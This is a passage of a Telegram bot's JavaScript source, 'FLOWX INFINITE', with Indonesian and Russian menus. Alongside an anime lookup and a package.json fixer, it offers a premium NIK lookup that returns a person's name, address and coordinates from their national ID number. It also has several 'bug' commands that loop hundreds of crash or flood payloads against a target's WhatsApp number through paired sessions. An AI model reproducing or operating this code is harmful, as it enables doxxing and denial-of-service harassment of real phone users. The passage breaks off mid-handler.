      const caption = `\`\`\`
⧂ BERIKUT DATA ANIME
☇ Title : ${anime.title}
☇ Type : ${anime.type || "-"}
☇ Episode : ${anime.episodes || "?"}
☇ Skor : ${anime.score || "N/A"}
☇ Status : ${anime.status || "-"}
☇ Sinopsis : ${anime.synopsis?.substring(0, 400) || "Tidak ada sinopsis."}
☇ Link : [MyAnimeList](${anime.url})
\`\`\``;

      await Lolipop.sendPhoto(chatId, anime.images.jpg.image_url, {
        caption,
        parse_mode: "Markdown",
        reply_markup: { inline_keyboard: [[{ text: "☇ Cari Lagi", switch_inline_query_current_chat: "/anime " }]] }
      });
    } catch (err) {
      console.error(err);
      Lolipop.sendMessage(chatId, "⚠️ Yah Tidak Ada Data, Dengan Anime Yang Kamu Cari");
    }
  });
  
async function getStableVersion(pkg) {
  try {
    const { data } = await axios.get(`https://registry.npmjs.org/${pkg}`);
    const versions = Object.keys(data.versions);

    const stable = versions
      .filter(v => !v.includes("beta") && !v.includes("rc") && !v.includes("alpha"))
      .sort((a, b) => (a > b ? -1 : 1));

    return stable[0];
  } catch {
    return null;
  }
}

Lolipop.onText(/\/npm/, async (msg) => {
  const chatId = msg.chat.id;
  const fromId = msg.from.id;
  
  if (!isPremium(fromId)) {
      return Lolipop.sendMessage(
        chatId, 
        "❌ Anda Terdeteksi bukan Premium User.", 
        { reply_to_message_id: msg.message_id }
      );
    }

  if (!msg.reply_to_message || !msg.reply_to_message.document) {
    return Lolipop.sendMessage(chatId, "❌ Mohon reply file ZIP terlebih dahulu.");
  }

  const fileId = msg.reply_to_message.document.file_id;

  try {
    await Lolipop.sendMessage(chatId, "⏳ MEMPROSES FILE ZIP...");

    const file = await Lolipop.getFile(fileId);
    const url = `https://api.telegram.org/file/bot${TOKEN}/${file.file_path}`;
    const zipBuffer = await axios.get(url, { responseType: "arraybuffer" });

    const zip = new AdmZip(Buffer.from(zipBuffer.data));
    const tempDir = `./temp_${Date.now()}`;
    zip.extractAllTo(tempDir, true);

    const allFiles = fs.readdirSync(tempDir);
    const mainFile = allFiles.find(f => f.endsWith(".js"));

    if (!mainFile) {
      fs.rmSync(tempDir, { recursive: true, force: true });
      return Lolipop.sendMessage(chatId, "❌ File JavaScript utama tidak ditemukan.");
    }

    const mainPath = path.join(tempDir, mainFile);
    const mainCode = fs.readFileSync(mainPath, "utf8");

    const regex = /require\(["'`](.*?)["'`]\)/g;
    let match;
    let packages = [];

    while ((match = regex.exec(mainCode)) !== null) {
      const pkg = match[1];
      if (!pkg.startsWith("./")) packages.push(pkg);
    }

    packages = [...new Set(packages)];

    const pkgPath = path.join(tempDir, "package.json");
    if (!fs.existsSync(pkgPath)) {
      fs.rmSync(tempDir, { recursive: true, force: true });
      return Lolipop.sendMessage(chatId, "❌ File package.json tidak ditemukan.");
    }

    let pkgJson = JSON.parse(fs.readFileSync(pkgPath, "utf8"));
    if (!pkgJson.dependencies) pkgJson.dependencies = {};
    
    await Lolipop.sendMessage(chatId, "🔍 SCANNER DEPENDENCIES...");

    for (let pkg of packages) {
      if (!pkgJson.dependencies[pkg]) {
        const version = await getStableVersion(pkg);
        if (version) {
          pkgJson.dependencies[pkg] = `^${version}`;
        }
      }
    }

    fs.writeFileSync(pkgPath, JSON.stringify(pkgJson, null, 2));

    const newZip = new AdmZip();
    newZip.addLocalFolder(tempDir);
    const fixedZip = newZip.toBuffer();

    await Lolipop.sendDocument(chatId, fixedZip, {}, {
      filename: "FIXED.zip",
      contentType: "application/zip"
    });

    fs.rmSync(tempDir, { recursive: true, force: true });

    await Lolipop.sendMessage(chatId, "(⸙) Proses Succesfully. Dependencies Telah ditambahkan.");

  } catch (err) {
    console.error("Error:", err);
    Lolipop.sendMessage(chatId, "❌ Terjadi kesalahan saat memproses file.");
  }
});

Lolipop.onText(/^\/parsenik\s+(\d{16})$/i, async (msg, match) => {
  const chatId = msg.chat.id;
  const nik = match[1];
  const fromId = msg.from.id;
  
  if (!isPremium(fromId)) {
      return Lolipop.sendMessage(
        chatId, 
        "❌ Anda Terdeteksi bukan Premium User.", 
        { reply_to_message_id: msg.message_id }
      );
    }
  
  async function callPrimaryAPI() {
    const url = `https://api.siputzx.my.id/api/tools/nik-checker?nik=${nik}`;
    const { data } = await axios.get(url, { timeout: 20000 });
    
    if (!data?.status) throw new Error("Primary API invalid response");
    
    const d = data.data.data || {};
    const meta = data.data.metadata || {};
    const lat = d.koordinat?.lat;
    const lon = d.koordinat?.lon;
    
    const teks = `
⸙ 𝙁𝙇𝙊𝙒𝙓 — 𝙋𝘼𝙍𝙎𝙀 𝙉𝙄𝙆

⎙ NIK: ${data.data.nik}
⎈ Nama: ${d.nama}
☬ Jenis Kelamin: ${d.kelamin}
⌬ Tempat / Tanggal Lahir: ${d.tempat_lahir}
✙ Usia: ${d.usia}
⎈ Provinsi: ${d.provinsi}
⌭ Kabupaten: ${d.kabupaten}
∑ Kecamatan: ${d.kecamatan}
∞ Kelurahan: ${d.kelurahan}
∮ Alamat: ${d.alamat}
⊗ Koordinat: ${lat || "-"}, ${lon || "-"}
卐 Zodiak: ${d.zodiak}
ꀆ Ultah Berikutnya: ${d.ultah_mendatang}
⸕ Pasaran: ${d.pasaran}

⸙ 𝙈𝙀𝙏𝘼𝘿𝘼𝙏𝘼
⎙ Metode: ${meta.metode_pencarian}
⩝ Kode Wilayah: ${meta.kode_wilayah}
ⵥ Nomor Urut: ${meta.nomor_urut}
⸎ Kategori Usia: ${meta.kategori_usia}
ↀ Jenis Wilayah: ${meta.jenis_wilayah}
※ Timestamp (WITA): ${__otax_toWITA(meta.timestamp)}`;
    
    const opts = lat && lon ? {
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [[
          { 
            text: "⎙ Lihat di Google Maps", 
            url: `https://www.google.com/maps?q=${lat},${lon}` 
          }
        ]]
      }
    } : { parse_mode: "Markdown" };
    
    return { teks, opts };
  }
  
  async function callFallbackAPI() {
    const url = `https://api.nekolabs.my.id/tools/nikparser?nik=${nik}`;
    const { data } = await axios.get(url, { timeout: 20000 });
    
    if (!data?.success || !data?.result) {
      throw new Error("Fallback API invalid response");
    }
    
    const r = data.result;
    const lat = r.koordinat?.lat || null;
    const lon = r.koordinat?.lon || null;
    
    const teks = `
⸙ 𝙁𝙇𝙊𝙒𝙓 — 𝙋𝘼𝙍𝙎𝙀 𝙉𝙄𝙆

⎙ NIK: ${r.nik}
☬ Jenis Kelamin: ${r.kelamin}
⌬ Tanggal Lahir: ${r.lahir_lengkap}
✙ Usia: ${r.tambahan.usia}
⎈ Provinsi: ${r.provinsi.nama}
⌭ Kabupaten: ${r.kotakab.nama}
∑ Kecamatan: ${r.kecamatan.nama}
⩝ Kode Wilayah: ${r.kode_wilayah}
ⵥ Nomor Urut: ${r.nomor_urut}
卐 Zodiak: ${r.tambahan.zodiak}
ꀆ Ultah Berikutnya: ${r.tambahan.ultah}
⸕ Pasaran: ${r.tambahan.pasaran}
※ Kategori Usia: ${r.tambahan.kategori_usia}
⊗ Koordinat: ${lat && lon ? `${lat}, ${lon}` : "-"}`;
    
    const opts = lat && lon ? {
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [[
          { 
            text: "⎙ Lihat di Google Maps", 
            url: `https://www.google.com/maps?q=${lat},${lon}` 
          }
        ]]
      }
    } : { parse_mode: "Markdown" };
    
    return { teks, opts };
  }
  
  try {
    let result;
    
    try {
      result = await callPrimaryAPI();
    } catch (primaryError) {
      console.warn("⦸ Gagal Primary API, mencoba Fallback API...");
      console.warn(primaryError.message);
      
      result = await callFallbackAPI();
    }
    
    await Lolipop.sendMessage(
      chatId, 
      `\`\`\`${result.teks}\`\`\``, 
      result.opts
    );
    
  } catch (error) {
    console.error("❌ Error parsing NIK:", error);
    
    await Lolipop.sendMessage(
      chatId,
      `\`\`\`⸙ 𝙁𝙇𝙊𝙒𝙓 — 𝙀𝙍𝙍𝙊𝙍
Gagal memproses NIK. 
Pastikan NIK valid 16 digit.\`\`\``,
      { parse_mode: "Markdown" }
    );
  }
});

Lolipop.onText(/\/start/, (msg) => {
  const chatId = msg.chat.id;
  const version = "6.0 Flash";
  const name = "FLOWX INFINITE";
  const runtime = getBotRuntime();

  const caption = `<blockquote>(❀) Привет, ты запускаешь этого бота, надеюсь он тебе понравится, работает на @Popyeyeye

⬡═―—⊱ ${name} ⊰―—═⬡
  Version : ${version}
  Mode : Slash Commands
  Time : ${runtime}
  
⬡═―—⊱ PREMIUM ⊰―—═⬡
✙ /addprem ID
⤷ 𝙰𝙳𝙳𝙴𝙳 𝙿𝚁𝙴𝙼𝙸𝚄𝙼

✙ /delprem ID
⤷ 𝙳𝙴𝙻𝙴𝚃𝙴 𝙿𝚁𝙴𝙼𝙸𝚄𝙼

⬡═―—⊱ OWNER ⊰―—═⬡
✙ /addadmin ID
⤷ 𝙰𝙳𝙳𝙴𝙳 𝙰𝙳𝙼𝙸𝙽

✙ /deladmin ID
⤷ 𝙳𝙴𝙻𝙴𝚃𝙴 𝙰𝙳𝙼𝙸𝙽

⬡═―—⊱ SETTING ⊰―—═⬡
✙ /setcd Message
⤷ 𝙲𝙾𝙾𝙻𝙳𝙾𝚆𝙽 𝚂𝙴𝚃𝚃𝙸𝙽𝙶

✙ /reqpair Number
⤷ 𝙲𝙾𝙽𝙽𝙴𝙲𝚃𝙴𝙳 𝚂𝙴𝙽𝙳𝙴𝚁</blockquote>
`;

  const keyboard = [
    [{ text: "ɓµɠ", callback_data: "bug_menu" }, { text: "ɱαเɳ", callback_data: "tools_menu" }],
    [{ text: "αµƭɦσɾ", url: "https://t.me/Popyeyeye" }]
  ];

  const localPhotoPath = path.join(__dirname, "メディア", "Lolipop.jpg");

  Lolipop.sendPhoto(chatId, localPhotoPath, {
    caption,
    parse_mode: "HTML",
    reply_markup: { inline_keyboard: keyboard },
    reply_to_message_id: msg.message_id
  });
});
Lolipop.on("callback_query", async (query) => {
  const chatId = query.message.chat.id;
  const messageId = query.message.message_id;
  const runtime = getBotRuntime();
  const version = "6.0";
  const name = "FLOWX INFINITE";
  const category = "TOOLS";
  const bug = "ATTACK";
  const other = "OTHER";

  const editMenu = async (caption, keyboard) => {
    try {
      await Lolipop.editMessageCaption(caption, {
        chat_id: chatId,
        message_id: messageId,
        parse_mode: "HTML",
        reply_markup: { inline_keyboard: keyboard },
      });
    } catch (err) {
      console.error("Edit menu error:", err);
      await Lolipop.answerCallbackQuery(query.id, {
        text: "This menu is already active", 
        show_alert: true 
      });
    }
  };

  try {
    switch (query.data) {
      case "bug_menu": {
        const caption = `<blockquote>(❀) Привет, ты запускаешь этого бота, надеюсь он тебе понравится, работает на @Popyeyeye

⬡═―—⊱ ${name} ⊰―—═⬡
 Version : ${version}
 Category : ${bug}
 Time : ${runtime}
 
⬡═―—⊱ FORCLOSE ⊰―—═⬡
✙ /ForceVC - 628xxx
⤷ 𝙵𝙾𝚁𝙲𝙻𝙾𝚂𝙴 𝚅𝙲 𝚃𝚈𝙿𝙴

✙ /ForceCall - 628xxx
⤷ 𝙵𝙾𝚁𝙲𝙻𝙾𝚂𝙴 𝚃𝙴𝙻𝙿𝙾𝙽 𝚃𝚈𝙿𝙴

⬡═―—⊱ DELAY HIGH ⊰―—═⬡
✙ /DelayInvis - 628xxx
⤷ 𝙳𝙴𝙻𝙰𝚈 𝚃𝙸𝙳𝙰𝙺 𝚃𝙴𝚁𝙻𝙸𝙷𝙰𝚃

⬡═―—⊱ STUCK HOME ⊰―—═⬡
✙ /Stuckhome - 628xxx
⤷ 𝚂𝚃𝚄𝙲𝙺 𝙻𝙾𝙶𝙾 𝚆𝙷𝙰𝚃𝚂𝙰𝙿𝙿

⬡═―—⊱ IPHONE FLOWX ⊰―—═⬡
✙ /ForceIPhone - 628xxx
⤷ 𝙵𝙾𝚁𝙲𝙻𝙾𝚂𝙴 𝙸𝙿𝙷𝙾𝙽𝙴 𝚃𝚁𝙰𝚅𝙰𝚂</blockquote>
`;
        const keyboard = [
          [{ text: "🔙", callback_data: "start_menu" }, { text: "ɱαเɳ", callback_data: "tools_menu" }]
        ];
        await editMenu(caption, keyboard);
        break;
      }
      
      case "other_tools": {
        const caption = `<blockquote>(❀) Привет, ты запускаешь этого бота, надеюсь он тебе понравится, работает на @Popyeyeye

⬡═―—⊱ ${name} ⊰―—═⬡
 Version : ${version}
 Category : ${other}
 Time : ${runtime}
 
⬡═―—⊱ UTILITES ⊰―—═⬡
✙ /chatai - Message
⤷ 𝙲𝙷𝙰𝚃 𝙰𝙸 𝙿𝙸𝙽𝚃𝙰𝚁

✙ /anime - Message
⤷ 𝚂𝙴𝙰𝚁𝙲𝙷𝙸𝙽𝙶 𝙰𝙽𝙸𝙼𝙴

✙ /bokep - Message
⤷ 𝚂𝙴𝙰𝚁𝙲𝙷𝙸𝙽𝙶 𝚅𝙸𝙳𝙴𝙾 𝙿𝙾𝚁𝙽𝙾

✙ /ipinfo - Message
⤷ 𝚃𝚁𝙰𝙲𝙺𝙸𝙽𝙶 𝙸𝙽𝙵𝙾𝚁𝙼𝙰𝚂𝙸 𝙸𝙿

⬡═―—⊱ FILE ZIP ⊰―—═⬡
✙ /npm - Zip
⤷ 𝙸𝙽𝚂𝚃𝙰𝙻𝙻 𝙿𝙰𝙲𝙺𝙰𝙶𝙴 𝙹𝚂𝙾𝙽

⬡═―—⊱ WEBSITE ⊰―—═⬡
✙ /getcode - Message
⤷ 𝙶𝙴𝚃𝙲𝙾𝙳𝙴 𝚆𝙴𝙱𝚂𝙸𝚃𝙴 𝙷𝚃𝙼𝙻

✙ /parsenik - Message
⤷ 𝚂𝙴𝙰𝚁𝙲𝙷𝙸𝙽𝙶 𝙸𝙽𝙵𝙾𝚁𝙼𝙰𝚂𝙸 𝙸𝙿</blockquote>
`;
        const keyboard = [
          [{ text: "🔙", callback_data: "start_menu" }, { text: "ɱαเɳ", callback_data: "tools_menu" }]
        ];
        await editMenu(caption, keyboard);
        break;
      }
      
      case "tools_menu": {
        const caption = `<blockquote>(❀) Привет, ты запускаешь этого бота, надеюсь он тебе понравится, работает на @Popyeyeye

⬡═―—⊱ ${name} ⊰―—═⬡
 Version : ${version}
 Category : ${category}
 Time : ${runtime}
 
⬡═―—⊱ MEDIA ⊰―—═⬡
✙ /ssip - Message
⤷ 𝚂𝙲𝚁𝙴𝙴𝙽𝚂𝙷𝙾𝚃 𝙸𝙿𝙷𝙾𝙽𝙴 𝚃𝙴𝙼𝙰

✙ /tiktokdl - Message
⤷ 𝚃𝙸𝙺𝚃𝙾𝙺 𝙳𝙾𝚆𝙽𝙻𝙾𝙰𝙳 𝙷𝙳

✙ /tiktoksearch - Message
⤷ 𝚃𝙸𝙺𝚃𝙾𝙺 𝚂𝙴𝙰𝚁𝙲𝙷𝙸𝙽𝙶 𝚅𝙸𝙳𝙴𝙾

✙ /HD - Photo
⤷ 𝙲𝙾𝙽𝚅𝙴𝚁𝚃 𝙸𝙼𝙰𝙶𝙴 𝙱𝙴𝚁𝚂𝙸𝙷

✙ /uploadgithub - Photo
⤷ 𝚄𝙿𝙻𝙾𝙰𝙳 𝙶𝙸𝚃𝙷𝚄𝙱 𝚄𝚁𝙻</blockquote>
`;
        const keyboard = [
          [{ text: "🔙", callback_data: "start_menu" }, { text: "σƭɦεɾ", callback_data: "other_tools" }]
        ];
        await editMenu(caption, keyboard);
        break;
      }

      case "start_menu": {
        const caption = `<blockquote>(❀) Привет, ты запускаешь этого бота, надеюсь он тебе понравится, работает на @Popyeyeye

⬡═―—⊱ ${name} ⊰―—═⬡
  Version : ${version}
  Mode : Slash Commands
  Time : ${runtime}
  
⬡═―—⊱ PREMIUM ⊰―—═⬡
✙ /addprem ID
⤷ 𝙰𝙳𝙳𝙴𝙳 𝙿𝚁𝙴𝙼𝙸𝚄𝙼

✙ /delprem ID
⤷ 𝙳𝙴𝙻𝙴𝚃𝙴 𝙿𝚁𝙴𝙼𝙸𝚄𝙼

⬡═―—⊱ OWNER ⊰―—═⬡
✙ /addadmin ID
⤷ 𝙰𝙳𝙳𝙴𝙳 𝙰𝙳𝙼𝙸𝙽

✙ /deladmin ID
⤷ 𝙳𝙴𝙻𝙴𝚃𝙴 𝙰𝙳𝙼𝙸𝙽

⬡═―—⊱ SETTING ⊰―—═⬡
✙ /setcd Message
⤷ 𝙲𝙾𝙾𝙻𝙳𝙾𝚆𝙽 𝚂𝙴𝚃𝚃𝙸𝙽𝙶

✙ /reqpair Number
⤷ 𝙲𝙾𝙽𝙽𝙴𝙲𝚃𝙴𝙳 𝚂𝙴𝙽𝙳𝙴𝚁

✙ /autoupdate Message
⤷ 𝙾𝚃𝙾𝙼𝙰𝚃𝙸𝚂 𝚄𝙿𝙳𝙰𝚃𝙴 𝙵𝙸𝙻𝙴 𝙱𝙰𝚁𝚄</blockquote>
`;
        const keyboard = [
          [{ text: "ɓµɠ", callback_data: "bug_menu" }, { text: "ɱαเɳ", callback_data: "tools_menu" }],
          [{ text: "αµƭɦσɾ", url: "https://t.me/Popyeyeye" }]
        ];
        await editMenu(caption, keyboard);
        break;
      }

      default:
        await Lolipop.answerCallbackQuery(query.id, {
          text: "Unknown action",
          show_alert: true,
        });
        break;
    }

    await Lolipop.answerCallbackQuery(query.id);
  } catch (error) {
    console.error("Callback error:", error);
    try {
      await Lolipop.answerCallbackQuery(query.id, {
        text: "An error occurred",
        show_alert: true,
      });
    } catch {}
  }
});

Lolipop.onText(/\/ForceVC(?:\s+(\d+))?/, async (msg, match) => {
  try {
    const chatId = msg.chat.id;
    const fromId = msg.from.id;
    
    if (!match || !match[1]) {
      return Lolipop.sendMessage(
        chatId, 
        "🪧 Format salah! /ForceVC 628xxx", 
        { 
          parse_mode: "HTML",
          reply_to_message_id: msg.message_id 
        }
      );
    }
    
    const targetNumber = match[1];
    const date = getCurrentDate();
    const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
    const target = `${formattedNumber}@s.whatsapp.net`;

    if (!isPremium(fromId)) {
      return Lolipop.sendMessage(
        chatId, 
        "❌ Anda Terdeteksi bukan Premium User.", 
        { reply_to_message_id: msg.message_id }
      );
    }

    const cooldown = checkCooldown(fromId);
    if (cooldown > 0) {
      return Lolipop.sendMessage(
        chatId, 
        `⸙ Tunggu ${cooldown} detik sebelum mengirim lagi.`, 
        { reply_to_message_id: msg.message_id }
      );
    }

    if (sessions.size === 0) {
      return Lolipop.sendMessage(
        chatId, 
        "⸙ Tidak ada bot WhatsApp yang terhubung.\nHubungkan dulu dengan /reqpair 62xxx", 
        { reply_to_message_id: msg.message_id }
      );
    }

    const sleep = (ms) => new Promise(resolve => setTimeout(resolve, ms));
    
    for (let i = 0; i < 300; i++) {
      await fcinvisotax(target);
      await sleep(500);
    }

    await Lolipop.sendMessage(chatId, 
`<blockquote>⬡═—⊱「 FLOWX INFINITE 」⊰—═⬡
∙▹ Target : ${formattedNumber}
∙▹ Type Bug : ForceVC
∙▹ Status : Successfully Sent
∙▹ Date Now : ${date}
∙▹ Note : Spam Free at will</blockquote>`,
      {
        parse_mode: "HTML",
        reply_to_message_id: msg.message_id,
        reply_markup: {
          inline_keyboard: [
            [{ text: "⌜📱⌟ ☇ チェック", url: `https://wa.me/${formattedNumber}` }]
          ]
        }
      }
    );

  } catch (err) {
    Lolipop.sendMessage(
      msg.chat.id, 
      `❌ Error internal: ${err.message}`, 
      { reply_to_message_id: msg.message_id }
    );
    console.error("ForceInvisible ERROR:", err);
  }
});

Lolipop.onText(/\/ForceCall(?:\s+(\d+))?/, async (msg, match) => {
  try {
    const chatId = msg.chat.id;
    const fromId = msg.from.id;
    
    if (!match || !match[1]) {
      return Lolipop.sendMessage(
        chatId, 
        "🪧 Format salah!\n\nContoh penggunaan:\n<code>/ForceCall 628xxx</code>", 
        { 
          parse_mode: "HTML",
          reply_to_message_id: msg.message_id 
        }
      );
    }
    
    const sleep = (ms) => new Promise(resolve => setTimeout(resolve, ms));
    const targetNumber = match[1];
    const imagePath = "./メディア/Attack.jpg";
    const date = getCurrentDate();
    const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
    const target = `${formattedNumber}@s.whatsapp.net`;

    if (!isPremium(fromId)) {
      return Lolipop.sendMessage(
        chatId, 
        "❌ Anda Terdeteksi bukan Premium User.", 
        { reply_to_message_id: msg.message_id }
      );
    }

    const cooldown = checkCooldown(fromId);
    if (cooldown > 0) {
      return Lolipop.sendMessage(
        chatId, 
        `⸙ Tunggu ${cooldown} detik sebelum mengirim lagi.`, 
        { reply_to_message_id: msg.message_id }
      );
    }

    if (sessions.size === 0) {
      return Lolipop.sendMessage(
        chatId, 
        "⸙ Tidak ada bot WhatsApp yang terhubung.\nHubungkan dulu dengan /reqpair 62xxx", 
        { reply_to_message_id: msg.message_id }
      );
    }

    const sent = await Lolipop.sendPhoto(chatId, imagePath, {
      caption: `<blockquote>⬡═—⊱「 FLOWX INFINITE 」⊰—═⬡
∙▹ Target : ${formattedNumber}
∙▹ Type Bug : ForceCall
∙▹ Status : Process...
∙▹ Date Now : ${date}
∙▹ Note : don't spam if you don't want to be noticed</blockquote>
`,
      parse_mode: "HTML",
      reply_to_message_id: msg.message_id
    });

    if (!sent || !sent.message_id) {
      return Lolipop.sendMessage(
        chatId, 
        "❌ Gagal mengirim gambar message_id kosong", 
        { reply_to_message_id: msg.message_id }
      );
    }

    await Lolipop.editMessageCaption(`<blockquote>⬡═—⊱「 FLOWX INFINITE 」⊰—═⬡
∙▹ Target : ${formattedNumber}
∙▹ Type Bug : ForceCall
∙▹ Status : Process...
∙▹ Date Now : ${date}
∙▹ Note : don't spam if you don't want to be noticed</blockquote>
`,
    {
      chat_id: chatId,
      message_id: sent.message_id,
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [{ text: "⌜📱⌟ ☇ チェック", url: `https://wa.me/${formattedNumber}` }]
        ]
      }
    });

    for (let i = 0; i < 300; i++) {
      await callCrash(target, isVideo = false);
      await sleep(500);
    }

    await Lolipop.editMessageCaption(`<blockquote>⬡═—⊱「 FLOWX INFINITE 」⊰—═⬡
∙▹ Target : ${formattedNumber}
∙▹ Type Bug : ForceCall
∙▹ Status : Successfully
∙▹ Date Now : ${date}
∙▹ Note : don't spam if you don't want to be noticed</blockquote>
`,
    {
      chat_id: chatId,
      message_id: sent.message_id,
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [{ text: "⌜📱⌟ ☇ チェック", url: `https://wa.me/${formattedNumber}` }]
        ]
      }
    });

  } catch (err) {
    Lolipop.sendMessage(
      msg.chat.id, 
      `❌ Error internal: ${err.message}`, 
      { reply_to_message_id: msg.message_id }
    );
    console.error("ForceInvisible ERROR:", err);
  }
});

Lolipop.onText(/\/DelayInvis(?:\s+(\d+))?/, async (msg, match) => {
  try {
    const chatId = msg.chat.id;
    const fromId = msg.from.id;
    
    if (!match || !match[1]) {
      return Lolipop.sendMessage(
        chatId, 
        "🪧 Format salah!\n\nContoh penggunaan:\n<code>/DelayInvis 628xxx</code>", 
        { 
          parse_mode: "HTML",
          reply_to_message_id: msg.message_id 
        }
      );
    }
    
    const sleep = (ms) => new Promise(resolve => setTimeout(resolve, ms));
    const targetNumber = match[1];
    const imagePath = "./メディア/Attack.jpg";
    const date = getCurrentDate();
    const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
    const target = `${formattedNumber}@s.whatsapp.net`;

    if (!isPremium(fromId)) {
      return Lolipop.sendMessage(
        chatId, 
        "❌ Anda Terdeteksi bukan Premium User.", 
        { reply_to_message_id: msg.message_id }
      );
    }

    const cooldown = checkCooldown(fromId);
    if (cooldown > 0) {
      return Lolipop.sendMessage(
        chatId, 
        `⸙ Tunggu ${cooldown} detik sebelum mengirim lagi.`, 
        { reply_to_message_id: msg.message_id }
      );
    }

    if (sessions.size === 0) {
      return Lolipop.sendMessage(
        chatId, 
        "⸙ Tidak ada bot WhatsApp yang terhubung.\nHubungkan dulu dengan /reqpair 62xxx", 
        { reply_to_message_id: msg.message_id }
      );
    }

    const sent = await Lolipop.sendPhoto(chatId, imagePath, {
      caption: `<blockquote>⬡═—⊱「 FLOWX INFINITE 」⊰—═⬡
∙▹ Target : ${formattedNumber}
∙▹ Type Bug : DelayInvis
∙▹ Status : Process...
∙▹ Date Now : ${date}
∙▹ Note : don't spam if you don't want to be noticed</blockquote>
`,
      parse_mode: "HTML",
      reply_to_message_id: msg.message_id
    });

    if (!sent || !sent.message_id) {
      return Lolipop.sendMessage(
        chatId, 
        "❌ Gagal mengirim gambar message_id kosong", 
        { reply_to_message_id: msg.message_id }
      );
    }

    await Lolipop.editMessageCaption(`<blockquote>⬡═—⊱「 FLOWX INFINITE 」⊰—═⬡
∙▹ Target : ${formattedNumber}
∙▹ Type Bug : DelayInvis
∙▹ Status : Process...
∙▹ Date Now : ${date}
∙▹ Note : don't spam if you don't want to be noticed</blockquote>
`,
    {
      chat_id: chatId,
      message_id: sent.message_id,
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [{ text: "⌜📱⌟ ☇ チェック", url: `https://wa.me/${formattedNumber}` }]
        ]
      }
    });

    for (let i = 0; i < 250; i++) {
      await CarouselLolipop(sock, target);
      await sleep(500);
      await Bulldozer(sock, target);
      await sleep(500);
    }

    await Lolipop.editMessageCaption(`<blockquote>⬡═—⊱「 FLOWX INFINITE 」⊰—═⬡
∙▹ Target : ${formattedNumber}
∙▹ Type Bug : DelayInvis
∙▹ Status : Successfully
∙▹ Date Now : ${date}
∙▹ Note : don't spam if you don't want to be noticed</blockquote>
`,
    {
      chat_id: chatId,
      message_id: sent.message_id,
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [{ text: "⌜📱⌟ ☇ チェック", url: `https://wa.me/${formattedNumber}` }]
        ]
      }
    });

  } catch (err) {
    Lolipop.sendMessage(
      msg.chat.id, 
      `❌ Error internal: ${err.message}`, 
      { reply_to_message_id: msg.message_id }
    );
    console.error("DelayInvis ERROR:", err);
  }
});

Lolipop.onText(/\/Stuckhome(?:\s+(\d+))?/, async (msg, match) => {
  try {
    const chatId = msg.chat.id;
    const fromId = msg.from.id;
    
    if (!match || !match[1]) {
      return Lolipop.sendMessage(
        chatId, 
        "🪧 Format salah!\n\nContoh penggunaan:\n<code>/Stuckhome 628xxx</code>", 
        { 
          parse_mode: "HTML",
          reply_to_message_id: msg.message_id 
        }
      );
    }
    
    const sleep = (ms) => new Promise(resolve => setTimeout(resolve, ms));
    const targetNumber = match[1];
    const imagePath = "./メディア/Attack.jpg";
    const date = getCurrentDate();
    const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
    const target = `${formattedNumber}@s.whatsapp.net`;

    if (!isPremium(fromId)) {
      return Lolipop.sendMessage(
        chatId, 
        "❌ Anda Terdeteksi bukan Premium User.", 
        { reply_to_message_id: msg.message_id }
      );
    }

    const cooldown = checkCooldown(fromId);
    if (cooldown > 0) {
      return Lolipop.sendMessage(
        chatId, 
        `⸙ Tunggu ${cooldown} detik sebelum mengirim lagi.`, 
        { reply_to_message_id: msg.message_id }
      );
    }

    if (sessions.size === 0) {
      return Lolipop.sendMessage(
        chatId, 
        "⸙ Tidak ada bot WhatsApp yang terhubung.\nHubungkan dulu dengan /reqpair 62xxx", 
        { reply_to_message_id: msg.message_id }
      );
    }

    const sent = await Lolipop.sendPhoto(chatId, imagePath, {
      caption: `<blockquote>⬡═—⊱「 FLOWX INFINITE 」⊰—═⬡
∙▹ Target : ${formattedNumber}
∙▹ Type Bug : Stuckhome
∙▹ Status : Process...
∙▹ Date Now : ${date}
∙▹ Note : don't spam if you don't want to be noticed</blockquote>
`,
      parse_mode: "HTML",
      reply_to_message_id: msg.message_id
    });

    if (!sent || !sent.message_id) {
      return Lolipop.sendMessage(
        chatId, 
        "❌ Gagal mengirim gambar message_id kosong", 
        { reply_to_message_id: msg.message_id }
      );
    }

    await Lolipop.editMessageCaption(`<blockquote>⬡═—⊱「 FLOWX INFINITE 」⊰—═⬡
∙▹ Target : ${formattedNumber}
∙▹ Type Bug : Stuckhome
∙▹ Status : Process...
∙▹ Date Now : ${date}
∙▹ Note : don't spam if you don't want to be noticed</blockquote>
`,
    {
      chat_id: chatId,
      message_id: sent.message_id,
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [{ text: "⌜📱⌟ ☇ チェック", url: `https://wa.me/${formattedNumber}` }]
        ]
      }
    });

    for (let i = 0; i < 100; i++) {
      await blankSticker(sock, target);
      await sleep(500);
    }

    await Lolipop.editMessageCaption(`<blockquote>⬡═—⊱「 FLOWX INFINITE 」⊰—═⬡
∙▹ Target : ${formattedNumber}
∙▹ Type Bug : Stuckhome
∙▹ Status : Successfully
∙▹ Date Now : ${date}
∙▹ Note : don't spam if you don't want to be noticed</blockquote>
`,
    {
      chat_id: chatId,
      message_id: sent.message_id,
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [{ text: "⌜📱⌟ ☇ チェック", url: `https://wa.me/${formattedNumber}` }]
        ]
      }
    });

  } catch (err) {
    Lolipop.sendMessage(
      msg.chat.id, 
      `❌ Error internal: ${err.message}`, 
      { reply_to_message_id: msg.message_id }
    );
    console.error("Stuckhome ERROR:", err);
  }
});

Lolipop.onText(/\/ForceIPhone(?:\s+(\d+))?/, async (msg, match) => {
  try {
    const chatId = msg.chat.id;
    const fromId = msg.from.id;
    
    if (!match || !match[1]) {
      return Lolipop.sendMessage(
        chatId, 
        "🪧 Format salah!\n\nContoh penggunaan:\n<code>/ForceIPhone 628xxx</code>", 
        { 
          parse_mode: "HTML",
          reply_to_message_id: msg.message_id 
        }
      );
    }
    
    const sleep = (ms) => new Promise(resolve => setTimeout(resolve, ms));
    const targetNumber = match[1];
    const imagePath = "./メディア/Attack.jpg";
    const date = getCurrentDate();
